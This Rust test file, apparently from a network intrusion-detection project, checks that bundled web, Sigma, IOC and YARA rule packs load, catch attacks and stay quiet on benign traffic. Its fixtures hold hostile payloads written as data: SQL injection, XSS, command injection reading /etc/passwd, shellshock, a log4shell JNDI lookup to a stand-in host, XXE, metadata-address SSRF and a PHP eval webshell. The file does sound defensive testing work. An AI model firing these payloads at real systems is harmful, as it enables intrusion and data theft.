use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr};

use crate::config::{CrsConfig, SigmaConfig};
use crate::engine::WebEngine;
use crate::http::{HttpRequest, HttpResponse};
use crate::ioc::IocSet;
use crate::packet::FlowKey;
use crate::sigma::SigmaEngine;

fn crs_pack_path() -> String {
    format!("{}/rules/phylax/phylax-web.conf", env!("CARGO_MANIFEST_DIR"))
}

fn owasp_crs_dir() -> String {
    format!("{}/rules/crs", env!("CARGO_MANIFEST_DIR"))
}

fn sigma_dir() -> String {
    format!("{}/rules/sigma", env!("CARGO_MANIFEST_DIR"))
}

fn req(method: &str, uri: &str, headers: &[(&str, &str)], body: &[u8]) -> HttpRequest {
    let (path, query) = match uri.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (uri.to_string(), String::new()),
    };
    let mut headers: Vec<(String, String)> = headers
        .iter()
        .map(|(k, v)| (k.to_string(), v.to_string()))
        .collect();
    // Real HTTP/1.1 requests always carry a Host header, and a request with
    // a body carries a Content-Length. The CRS policy rules (920280, 920180)
    // treat their absence as an attack, so the fixtures have to look real.
    if !headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("host")) {
        headers.push(("Host".to_string(), "example.com".to_string()));
    }
    if !body.is_empty() && !headers.iter().any(|(k, _)| k.eq_ignore_ascii_case("content-length")) {
        headers.push(("Content-Length".to_string(), body.len().to_string()));
    }
    HttpRequest {
        method: method.to_string(),
        uri: uri.to_string(),
        path,
        query,
        version: "HTTP/1.1".to_string(),
        headers,
        body: body.to_vec(),
        body_truncated: false,
    }
}

fn flow() -> FlowKey {
    FlowKey {
        src: IpAddr::V4(Ipv4Addr::new(203, 0, 113, 9)),
        dst: IpAddr::V4(Ipv4Addr::new(192, 0, 2, 10)),
        sport: 40000,
        dport: 80,
        proto: 6,
    }
}

fn pack_engine() -> WebEngine {
    let cfg = CrsConfig {
        rule_pack: crs_pack_path(),
        ..Default::default()
    };
    WebEngine::from_config(&cfg).expect("bundled Phylax pack must load")
}

fn owasp_crs_engine() -> WebEngine {
    let cfg = CrsConfig {
        rule_pack: owasp_crs_dir(),
        ..Default::default()
    };
    WebEngine::from_config(&cfg).expect("vendored OWASP CRS must load")
}

#[test]
fn owasp_crs_pack_loads() {
    let engine = owasp_crs_engine();
    assert!(
        engine.rule_count() >= 100,
        "expected the OWASP CRS to load, got {} rules",
        engine.rule_count()
    );
}

#[test]
fn owasp_crs_scores_a_path_traversal() {
    let engine = owasp_crs_engine();
    let r = req("GET", "/../../etc/passwd", &[], b"");
    let v = engine.inspect(&r);
    assert!(
        v.matches.iter().any(|m| m.rule_id == 930100),
        "CRS path traversal rule did not fire: {:?}",
        v.matches
    );
    assert!(v.attack, "score={} threshold={}", v.score, v.threshold);
}

#[test]
fn owasp_crs_keeps_benign_traffic_clean() {
    let engine = owasp_crs_engine();
    let benign: Vec<(&str, HttpRequest)> = vec![
        ("plain page", req("GET", "/index.html?q=hello+world", &[("User-Agent", "Mozilla/5.0")], b"")),
        ("rest json", req("POST", "/api/users", &[("Content-Type", "application/json")], b"{\"name\":\"alice\",\"age\":30}")),
        ("paging", req("GET", "/orders?sort=asc&page=2&limit=50", &[], b"")),
    ];
    for (name, r) in &benign {
        let v = engine.inspect(r);
        assert!(
            !v.attack,
            "benign '{}' false positive: score={} matches={:?}",
            name, v.score, v.matches
        );
    }
}

#[test]
fn crs_pack_loads() {
    let engine = pack_engine();
    assert!(
        engine.rule_count() >= 30,
        "expected wide pack, got {} rules",
        engine.rule_count()
    );
}

#[test]
fn crs_pack_detects_wide_attack_range() {
    let engine = pack_engine();
    let cases: Vec<(&str, HttpRequest)> = vec![
        (
            "sqli tautology",
            req("GET", "/item?id=1'%20OR%20'1'='1", &[], b""),
        ),
        (
            "sqli union select",
            req("GET", "/item?id=1%20union%20select%201,2,3", &[], b""),
        ),
        ("sqli time-based", req("GET", "/item?id=1%20and%20sleep(5)", &[], b"")),
        (
            "sqli stacked",
            req("GET", "/item?id=1;drop%20table%20users", &[], b""),
        ),
        (
            "xss script",
            req("GET", "/search?q=<script>alert(1)</script>", &[], b""),
        ),
        (
            "xss event handler",
            req("GET", "/p?bio=<img%20src=x%20onerror=alert(1)>", &[], b""),
        ),
        ("path traversal", req("GET", "/../../etc/passwd", &[], b"")),
        (
            "php filter wrapper",
            req("GET", "/x?f=php://filter/convert.base64-encode/resource=index", &[], b""),
        ),
        (
            "command injection",
            req("GET", "/ping?host=127.0.0.1;cat%20/etc/passwd", &[], b""),
        ),
        (
            "shellshock",
            req("GET", "/", &[("User-Agent", "() { :;}; /bin/bash")], b""),
        ),
        (
            "log4shell",
            req("GET", "/", &[("User-Agent", "${jndi:ldap://x/a}")], b""),
        ),
        (
            "ssti",
            req("POST", "/tpl", &[("Content-Type", "application/json")], b"{\"tpl\":\"{{config.__class__.__mro__}}\"}"),
        ),
        (
            "xxe",
            req("POST", "/xml", &[("Content-Type", "application/xml")], b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><r>&xxe;</r>"),
        ),
        (
            "ssrf metadata",
            req("GET", "/fetch?url=http://169.254.169.254/latest/meta-data/", &[], b""),
        ),
        (
            "webshell upload",
            req("POST", "/upload", &[("Content-Type", "multipart/form-data; boundary=B")], b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"shell.php\"\r\n\r\n<?php eval($_POST['x']); ?>\r\n--B--\r\n"),
        ),
        (
            "scanner user-agent",
            req("GET", "/", &[("User-Agent", "sqlmap/1.7")], b""),
        ),
        (
            "vulnerable endpoint probe",
            req("GET", "/actuator/env", &[], b""),
        ),
        (
            "deserialization",
            req("POST", "/api", &[("Content-Type", "application/octet-stream")], b"rO0ABXQABHRlc3Q="),
        ),
        (
            "jwt none",
            req("POST", "/api", &[("Content-Type", "application/json")], b"{\"alg\":\"none\"}"),
        ),
        (
            "crlf injection",
            req("GET", "/go?next=%0d%0aSet-Cookie:%20a=1", &[], b""),
        ),
    ];
    for (name, r) in &cases {
        let v = engine.inspect(r);
        assert!(
            v.attack,
            "pack missed attack '{}': score={} matches={:?}",
            name, v.score, v.matches
        );
    }
}

#[test]
fn crs_pack_keeps_benign_traffic_clean() {
    let engine = pack_engine();
    let benign: Vec<(&str, HttpRequest)> = vec![
        ("plain page", req("GET", "/index.html?q=hello+world", &[("User-Agent", "Mozilla/5.0")], b"")),
        ("rest json", req("POST", "/api/users", &[("Content-Type", "application/json")], b"{\"name\":\"alice\",\"age\":30}")),
        ("form post", req("POST", "/comment", &[("Content-Type", "application/x-www-form-urlencoded")], b"title=hello&body=nice+site")),
        ("image", req("GET", "/images/logo.png", &[("User-Agent", "curl/8.0")], b"")),
        ("paging", req("GET", "/orders?sort=asc&page=2&limit=50", &[], b"")),
    ];
    for (name, r) in &benign {
        let v = engine.inspect(r);
        assert!(
            !v.attack,
            "benign '{}' false positive: score={} matches={:?}",
            name, v.score, v.matches
        );
    }
}

#[test]
fn crs_pack_detects_outbound_leaks() {
    let engine = pack_engine();
    let r = req("GET", "/", &[], b"");
    let leak = HttpResponse {
        version: "HTTP/1.1".to_string(),
        status: 500,
        reason: "Internal Server Error".to_string(),
        headers: vec![],
        body: b"Fatal error: PDOException: SQLSTATE[42000]: Syntax error".to_vec(),
        body_truncated: false,
    };
    let v = engine.inspect_response(&r, &leak);
    assert!(v.attack, "outbound SQL error missed: {:?}", v.matches);

    let key_leak = HttpResponse {
        version: "HTTP/1.1".to_string(),
        status: 200,
        reason: "OK".to_string(),
        headers: vec![],
        body: b"-----BEGIN RSA PRIVATE KEY-----\nMIIE...".to_vec(),
        body_truncated: false,
    };
    assert!(engine.inspect_response(&r, &key_leak).attack);

    let clean = HttpResponse {
        version: "HTTP/1.1".to_string(),
        status: 200,
        reason: "OK".to_string(),
        headers: vec![("Content-Type".to_string(), "text/html".to_string())],
        body: b"<html><body>hello world</body></html>".to_vec(),
        body_truncated: false,
    };
    assert!(!engine.inspect_response(&r, &clean).attack);
}

fn sigma_engine() -> SigmaEngine {
    let cfg = SigmaConfig {
        enabled: true,
        rules_dir: sigma_dir(),
        per_rule_rate_limit_per_min: 0,
        max_state_entries: 20_000,
    };
    SigmaEngine::from_config(&cfg).expect("bundled Sigma pack must load")
}

#[test]
fn sigma_pack_loads_and_detects() {
    let mut eng = sigma_engine();
    assert!(
        eng.rule_count() >= 10,
        "expected Sigma pack >= 10 rules, got {}",
        eng.rule_count()
    );
    let key = flow();

    let cases: Vec<(&str, HttpRequest, Vec<&str>)> = vec![
        (
            "scanner UA",
            req("GET", "/", &[("User-Agent", "sqlmap/1.7")], b""),
            vec!["phylax-sigma-scanner-ua"],
        ),
        (
            "sql injection",
            req("GET", "/item?id=1 union select 1", &[], b""),
            vec!["phylax-sigma-sqli"],
        ),
        (
            "xss",
            req("GET", "/search?q=<script>alert(1)", &[], b""),
            vec!["phylax-sigma-xss"],
        ),
        (
            "traversal",
            req("GET", "/../../etc/passwd", &[], b""),
            vec!["phylax-sigma-traversal"],
        ),
        (
            "log4shell",
            req("GET", "/", &[("User-Agent", "${jndi:ldap://x/a}")], b""),
            vec!["phylax-sigma-log4shell"],
        ),
        (
            "webshell",
            req("POST", "/up", &[], b"<?php eval($_POST['x']); ?>"),
            vec!["phylax-sigma-webshell"],
        ),
        (
            "xxe",
            req("POST", "/xml", &[], b"<!DOCTYPE foo [<!ENTITY a SYSTEM \"file:///x\">]>"),
            vec!["phylax-sigma-xxe"],
        ),
        (
            "ssrf",
            req("GET", "/fetch?url=http://169.254.169.254/", &[], b""),
            vec!["phylax-sigma-ssrf"],
        ),
        (
            "uncommon method",
            req("TRACE", "/", &[], b""),
            vec!["phylax-sigma-method"],
        ),
    ];
    for (name, r, expected) in &cases {
        let ids: Vec<String> = eng.inspect(r, &key).into_iter().map(|m| m.rule_id).collect();
        for want in expected {
            assert!(
                ids.iter().any(|id| id == want),
                "Sigma missed '{}': expected {}, got {:?}",
                name, want, ids
            );
        }
    }

    let mut fields = HashMap::new();
    fields.insert("sni".to_string(), "evil.example".to_string());
    assert!(eng.inspect_fields(&fields).iter().any(|m| m.rule_id == "phylax-sigma-sni"));
    let mut fields = HashMap::new();
    fields.insert("query".to_string(), "abc.tunnel.example".to_string());
    assert!(eng.inspect_fields(&fields).iter().any(|m| m.rule_id == "phylax-sigma-dns"));
    let mut fields = HashMap::new();
    fields.insert("sc-status".to_string(), "500".to_string());
    fields.insert("response_body".to_string(), "SQLSTATE[42000] failure".to_string());
    assert!(eng
        .inspect_fields(&fields)
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-outbound-sqlerror"));
}

#[test]
fn sigma_phase_c_protocol_rules_load_and_match() {
    use crate::kerberos::parse_kerberos_message;
    use crate::proto::{kerberos_fields, rdp_fields, smb_fields, ssh_fields};
    use crate::rdp::parse_rdp;
    use crate::smb::SmbStream;
    use crate::ssh::parse_ssh_banner;

    let mut eng = sigma_engine();
    assert!(eng.rule_count() >= 15, "expected >= 15 Sigma rules, got {}", eng.rule_count());

    // Real SMB parser output -> ADMIN$ and svcctl rules (and benign IPC$ negative).
    let mut smb_stream = SmbStream::new();
    let tc = nb_smb_tree_connect("\\\\server\\ADMIN$", 11);
    let out = smb_stream.feed(&tc);
    assert_eq!(out.len(), 1);
    let ids: Vec<String> = eng
        .inspect_fields(&smb_fields(&flow(), &out[0]))
        .into_iter()
        .map(|m| m.rule_id)
        .collect();
    assert!(ids.contains(&"phylax-sigma-smb-admin-share".to_string()), "ADMIN$ rule did not fire: {:?}", ids);

    let mut smb_stream2 = SmbStream::new();
    let mut pipe_frames = nb_smb_tree_connect("\\\\server\\IPC$", 11);
    pipe_frames.extend_from_slice(&nb_smb_create("svcctl", 11));
    let out2 = smb_stream2.feed(&pipe_frames);
    assert_eq!(out2.len(), 2);
    assert!(eng
        .inspect_fields(&smb_fields(&flow(), &out2[0]))
        .iter()
        .all(|m| m.rule_id != "phylax-sigma-smb-admin-share"));
    assert!(eng
        .inspect_fields(&smb_fields(&flow(), &out2[1]))
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-smb-svcctl-pipe"));

    // Real Kerberos parser output -> RC4 rule (AES-only negative).
    let rc4_kerb = parse_kerberos_message(&as_req_with_etypes(&[23])).expect("rc4 as-req");
    assert!(eng
        .inspect_fields(&kerberos_fields(&flow(), "tcp", &rc4_kerb))
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-kerb-rc4"));
    let aes_kerb = parse_kerberos_message(&as_req_with_etypes(&[18, 23])).expect("aes as-req");
    assert!(!eng
        .inspect_fields(&kerberos_fields(&flow(), "tcp", &aes_kerb))
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-kerb-rc4"));

    // Real RDP parser output -> legacy rule (positive and negative).
    let legacy = parse_rdp(&rdp_cr(Some(0))).expect("legacy rdp cr");
    let ids: Vec<String> = eng
        .inspect_fields(&rdp_fields(&flow(), &legacy))
        .into_iter()
        .map(|m| m.rule_id)
        .collect();
    assert!(ids.contains(&"phylax-sigma-rdp-legacy".to_string()), "got {:?}", ids);

    let modern = parse_rdp(&rdp_cr(Some(3))).expect("modern rdp cr");
    assert!(!eng
        .inspect_fields(&rdp_fields(&flow(), &modern))
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-rdp-legacy"));

    // Real SSH parser output -> scanner rule.
    let ban = match parse_ssh_banner(b"SSH-2.0-NmapNSE_7.94\r\n") {
        Some(Ok(b)) => b,
        _ => panic!("ssh banner parse failed"),
    };
    assert!(eng
        .inspect_fields(&ssh_fields(&flow(), &ban, true))
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-ssh-scanner"));

    let normal_ssh = match parse_ssh_banner(b"SSH-2.0-OpenSSH_9.6\r\n") {
        Some(Ok(b)) => b,
        _ => panic!("openssh banner parse failed"),
    };
    assert!(!eng
        .inspect_fields(&ssh_fields(&flow(), &normal_ssh, true))
        .iter()
        .any(|m| m.rule_id == "phylax-sigma-ssh-scanner"));
}

fn nb_wrap(smb: &[u8]) -> Vec<u8> {
    let mut v = vec![
        0,
        ((smb.len() >> 16) & 0xff) as u8,
        ((smb.len() >> 8) & 0xff) as u8,
        (smb.len() & 0xff) as u8,
    ];
    v.extend_from_slice(smb);
    v
}

fn smb_hdr(cmd: u16, sid: u64) -> Vec<u8> {
    let mut h = vec![0u8; 64];
    h[0..4].copy_from_slice(b"\xfeSMB");
    h[4..6].copy_from_slice(&64u16.to_le_bytes());
    h[12..14].copy_from_slice(&cmd.to_le_bytes());
    h[40..48].copy_from_slice(&sid.to_le_bytes());
    h
}

fn put_u16le_str(v: &mut Vec<u8>, s: &str) -> (usize, usize) {
    let off = v.len();
    for u in s.encode_utf16() {
        v.extend_from_slice(&u.to_le_bytes());
    }
    (off, v.len() - off)
}

fn nb_smb_tree_connect(path: &str, sid: u64) -> Vec<u8> {
    let mut h = smb_hdr(3, sid);
    h.extend_from_slice(&9u16.to_le_bytes());
    h.extend_from_slice(&0u16.to_le_bytes());
    h.resize(72, 0);
    let (off, len) = put_u16le_str(&mut h, path);
    h[68..70].copy_from_slice(&(off as u16).to_le_bytes());
    h[70..72].copy_from_slice(&(len as u16).to_le_bytes());
    nb_wrap(&h)
}

fn nb_smb_create(name: &str, sid: u64) -> Vec<u8> {
    let mut h = smb_hdr(5, sid);
    h.extend_from_slice(&57u16.to_le_bytes());
    h.resize(120, 0);
    let (off, len) = put_u16le_str(&mut h, name);
    h[108..110].copy_from_slice(&(off as u16).to_le_bytes());
    h[110..112].copy_from_slice(&(len as u16).to_le_bytes());
    nb_wrap(&h)
}

fn der_tlv(tag: u8, val: &[u8]) -> Vec<u8> {
    let mut v = vec![tag, val.len() as u8];
    v.extend_from_slice(val);
    v
}

fn as_req_with_etypes(etypes: &[u8]) -> Vec<u8> {
    let mut et = Vec::new();
    for e in etypes {
        et.extend_from_slice(&der_tlv(0x02, &[*e]));
    }
    let mut body = Vec::new();
    body.extend_from_slice(&der_tlv(0xa8, &der_tlv(0x30, &et)));
    let mut req = der_tlv(0xa1, &der_tlv(0x02, &[5]));
    req.extend_from_slice(&der_tlv(0xa2, &der_tlv(0x02, &[10])));
    req.extend_from_slice(&der_tlv(0xa4, &der_tlv(0x30, &body)));
    der_tlv(0x6a, &der_tlv(0x30, &req))
}

fn rdp_cr(neg: Option<u32>) -> Vec<u8> {
    let mut inner = Vec::new();
    if let Some(proto) = neg {
        inner.extend_from_slice(&[1, 0, 8, 0]);
        inner.extend_from_slice(&proto.to_le_bytes());
    }
    let li = (inner.len() + 6) as u8;
    let mut x224 = vec![li, 0xe0, 0x00, 0x00, 0x00, 0x00, 0x00];
    x224.extend_from_slice(&inner);
    let total = (4 + x224.len()) as u16;
    let mut v = vec![3, 0, (total >> 8) as u8, total as u8];
    v.extend_from_slice(&x224);
    v
}

#[test]
fn ioc_pack_loads_and_matches() {
    let path = format!("{}/rules/ioc.txt", env!("CARGO_MANIFEST_DIR"));
    let set = IocSet::load(std::path::Path::new(&path)).expect("bundled IOC file must load");
    assert!(set.len() >= 9, "got {} entries", set.len());
    assert!(set.lookup("192.0.2.5".parse().unwrap()).is_some());
    assert!(set.lookup("198.51.100.7".parse().unwrap()).is_some());
    assert!(set.lookup("8.8.8.8".parse().unwrap()).is_none());
    assert!(set.lookup_domain("evil.example").is_some());
    assert!(set.lookup_domain("sub.evil.example").is_some());
    assert!(set.lookup_domain("not-evil.example").is_none());
    assert!(set.lookup_domain("x.bad.example").is_some());
}

#[cfg(feature = "yara")]
#[test]
fn yara_pack_loads_and_scans() {
    use crate::config::YaraConfig;
    use crate::yara::YaraEngine;
    let cfg = YaraConfig {
        enabled: true,
        mode: "escalation_only".to_string(),
        rules_dir: format!("{}/rules/yara", env!("CARGO_MANIFEST_DIR")),
        max_scan_bytes: 131_072,
    };
    let mut eng = YaraEngine::from_config(&cfg).expect("bundled YARA pack must compile");
    assert!(eng.rule_count() >= 6, "got {} rules", eng.rule_count());
    assert!(eng
        .scan(b"<?php eval($_POST['x']); ?>")
        .iter()
        .any(|h| h.rule == "phylax_webshell_php"));
    assert!(eng
        .scan(b"${jndi:ldap://evil/a}")
        .iter()
        .any(|h| h.rule == "phylax_log4shell_jndi"));
    assert!(eng.scan(b"hello world").is_empty());
}

#[test]
fn ssrf_obfuscated_ip_literals_detected() {
    let engine = pack_engine();
    for uri in [
        "http://0xa9fea9fe/latest/meta-data/",
        "http://2852039166/latest/meta-data/",
        "http://169.254.43518/",
        "http://0x7f000001/admin",
        "http://2130706433:8080/admin",
        "http://[::ffff:a9fe:a9fe]/",
        "http://user@0x7f000001:8080/",
    ] {
        let r = req("GET", uri, &[], b"");
        let v = engine.inspect(&r);
        assert!(
            v.matches.iter().any(|m| m.rule_id == 750051),
            "750051 did not fire for {}: {:?}",
            uri, v.matches
        );
    }
    for uri in [
        "http://example.com/article/12345",
        "/orders?order_id=2130706433",
        "http://192.0.2.55/public",
    ] {
        let r = req("GET", uri, &[], b"");
        let v = engine.inspect(&r);
        assert!(
            !v.matches.iter().any(|m| m.rule_id == 750051),
            "750051 false positive on {}: {:?}",
            uri, v.matches
        );
    }
}
